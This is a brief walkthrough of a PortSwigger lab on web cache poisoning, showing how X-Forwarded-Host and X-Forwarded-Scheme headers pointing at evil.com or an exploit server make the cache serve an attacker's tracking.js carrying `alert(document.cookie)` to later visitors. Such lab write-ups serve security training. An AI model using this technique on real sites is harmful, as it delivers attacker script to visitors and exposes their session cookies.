## Lab: Web cache poisoning with multiple headers
[Link here](https://portswigger.net/web-security/web-cache-poisoning/exploiting-design-flaws/lab-web-cache-poisoning-with-multiple-headers)

Website contains a vulnerability where it caches a file on the server. Basically a `JS` file that is requested at least twice in **less than a minute**, it's cached instead of serving it from backend.

When a static file is requested, response header `X-Cache` will be:
1. `X-Cache: miss` the first time when the file is served from server.
2. `X-Cache: hit` the second time when the file is served from cache.
### Exploit
File `/resources/js/tracking.js` is cached. Craft an exploit that dispatches another `tracking.js` file from an `attacker.website.com`

### Reconnaissance 
1. Send `GET /resources/js/tracking.js` to **Burp Repeater**
2. Add the header `X-Forwarded-Host` and `X-Forwarded-Scheme` to a value other than `https`, like:
   - `X-Forwarded-Host: evil.com`
   - `X-Forwarded-Scheme: nothttps`
3. Notice that response is a `302` that tries to fetch `https://evil.com/resources/js/tracking.js`

### Attack
1. Go to the exploit server and prepare `GET /resources/js/tracking.js` to serve with content:
```js
alert(document.cookie)
```
![alt text](image.png)

2. From **Burp Repeater** send `GET /resources/js/tracking.js`:
   - `X-Forwarded-Host: exploit-server.net`
   - `X-Forwarded-Scheme: nothttps`
3. Follow redirect. Notice `X-Cache: miss`
![alt text](image-1.png)

1. Refresh the page from the website and observe that `tracking.js` was cached and serves it with `alert(document.cookie)`
![alt text](image-2.png)